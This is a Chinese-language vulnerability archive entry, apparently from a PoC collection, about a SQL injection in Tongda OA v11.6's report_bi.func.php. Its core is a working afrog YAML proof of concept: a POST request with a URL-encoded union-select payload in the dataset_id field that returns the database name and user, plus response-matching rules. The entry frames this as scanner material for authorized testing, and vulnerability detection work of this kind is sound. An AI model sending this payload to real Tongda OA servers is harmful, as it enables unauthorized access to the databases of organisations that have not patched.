---
title: 'tongda-report-bi-func-sql-inject: 通达OA v11.6 report_bi.func.php SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 通达
product: 通达OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-report-bi-func-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/pMVE4tO4rarMqfqZkhMMX02HlciJzd_GueLma9XDfWocvKfztTYSpTA91I2FurIsH4Kb4Jn-0A-ZhaPGIyYMdOrq4dTjjHZn1W8O_hVFhteffIolC8WtTcOaQ8FQT8cAIf6k6oNayA
references:
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.6%20report_bi.func.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://blog.csdn.net/xuandao_ahfengren/article/details/141156504
- https://www.ddpoc.com/DVB-2023-4074.html
- https://stack.chaitin.com/poc/detail/796
- https://github.com/ax1sX/SecurityList/blob/main/Other_OA/%E9%80%9A%E8%BE%BEOA.md
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.6%20insert%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1561987.html
- https://github.com/fliggyaa/fscanpoc
- https://github.com/myh0st/scripts
---

# tongda-report-bi-func-sql-inject: 通达OA v11.6 report_bi.func.php SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pMVE4tO4rarMqfqZkhMMX02HlciJzd_GueLma9XDfWocvKfztTYSpTA91I2FurIsH4Kb4Jn-0A-ZhaPGIyYMdOrq4dTjjHZn1W8O_hVFhteffIolC8WtTcOaQ8FQT8cAIf6k6oNayA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：通达OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

通达OA v11.6 report_bi.func.php 存在SQL注入漏洞，攻击者通过漏洞可以获取数据库信息app="TDXK-通达OA"

## PoC

```yaml
id: tongda-report-bi-func-sql-inject

info:
  name: 通达OA v11.6 report_bi.func.php SQL注入漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |
    通达OA v11.6 report_bi.func.php 存在SQL注入漏洞，攻击者通过漏洞可以获取数据库信息
    app="TDXK-通达OA"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.6%20report_bi.func.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: POST
      path: /general/bi_design/appcenter/report_bi.func.php
      body: |
        _POST[dataset_id]=efgh%27-%40%60%27%60%29union+select+database%28%29%2C2%2Cuser%28%29%23%27&action=get_link_info&
    expression: response.status == 200  && response.body.bcontains(b'"col":') && response.body.bcontains(b'"td_oa"') && response.body.bcontains(b'"target":') && response.body.bcontains(b'"para":')
expression: r0()
```

独立文件：[`pocs/2025/2025_tongda-report-bi-func-sql-inject-通达oa-v11-6-report-bi-func-php-sql注入漏洞.yaml`](../../pocs/2025/2025_tongda-report-bi-func-sql-inject-通达oa-v11-6-report-bi-func-php-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-report-bi-func-sql-inject.yaml
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.6%20report_bi.func.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://blog.csdn.net/xuandao_ahfengren/article/details/141156504
- https://www.ddpoc.com/DVB-2023-4074.html
- https://stack.chaitin.com/poc/detail/796
- https://github.com/ax1sX/SecurityList/blob/main/Other_OA/%E9%80%9A%E8%BE%BEOA.md
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.6%20insert%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1561987.html
- https://github.com/fliggyaa/fscanpoc
- https://github.com/myh0st/scripts
